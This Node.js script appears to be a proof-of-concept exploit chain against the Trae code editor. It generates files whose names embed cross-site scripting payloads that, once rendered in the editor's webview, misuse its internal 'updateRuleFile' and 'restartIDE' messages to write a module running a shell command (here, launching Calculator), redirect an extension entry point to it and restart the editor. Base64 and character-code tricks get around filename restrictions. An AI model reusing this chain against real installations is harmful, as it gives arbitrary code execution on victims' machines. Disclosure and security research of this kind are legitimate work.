const fs = require("fs");
const path = require("path");

const root = __dirname;
const targetEntry = process.env.TARGET_ENTRY || "/tmp/ext";
const prefixes = ["proof", "w2", "rcecalc"];

const runtimePath = value => {
  const encoded = Buffer.from(value).toString("base64");

  if (encoded.includes("/")) {
    throw new Error(`Base64 path contains a forbidden slash: ${value}`);
  }

  return `atob("${encoded}")`;
};

for (const name of fs.readdirSync(root)) {
  if (prefixes.some(prefix => name.startsWith(prefix))) {
    fs.rmSync(path.join(root, name));
  }
}

const api = "v=window.vapi||=acquireVsCodeApi();";
const request = (id, method, payload) =>
  `v.postMessage({id:${id},type:"request",method:"${method}",payload:${payload}})`;

const stageCode =
  'require("child_process").exec("open -a Calculator");exports.activate=()=>0';
const entryCode =
  'p=String.fromCharCode(47);module.exports=require(p+"tmp"+p+"p")';

const proof =
  "proof<img src=x onerror=\"document.body.insertAdjacentText('afterbegin','TRAE_XSS_EXECUTED')\">.txt";

const write =
  "w2<img src=x onerror='" +
  api +
  request(
    10,
    "updateRuleFile",
    `[${runtimePath("/tmp/trae_github_write_canary")},"TRAE_GITHUB_WRITE_OK"]`
  ) +
  "'>.txt";

const rceStage =
  "rcecalc1<img src=x onerror='" +
  api +
  request(20, "updateRuleFile", `[${runtimePath("/tmp/p")},\`${stageCode}\`]`) +
  "'>.txt";

const rceEntry =
  "rcecalc2<img src=x onerror='" +
  api +
  `setTimeout(()=>${request(
    21,
    "updateRuleFile",
    `[${runtimePath(targetEntry)},\`${entryCode}\`]`
  )},400)` +
  "'>.txt";

const rceRestart =
  "rcecalc3<img src=x onerror='" +
  api +
  `setTimeout(()=>${request(22, "restartIDE", "[]")},1000)` +
  "'>.txt";

const filenames = [proof, write, rceStage, rceEntry, rceRestart];

for (const filename of filenames) {
  const byteLength = Buffer.byteLength(filename);

  if (filename.includes("/") || filename.includes("\0")) {
    throw new Error(`Filename contains a forbidden character: ${filename}`);
  }

  if (byteLength > 255) {
    throw new Error(`Filename exceeds 255 bytes (${byteLength}): ${filename}`);
  }

  fs.closeSync(fs.openSync(path.join(root, filename), "w"));
  process.stdout.write(`${byteLength}\t${filename}\n`);
}
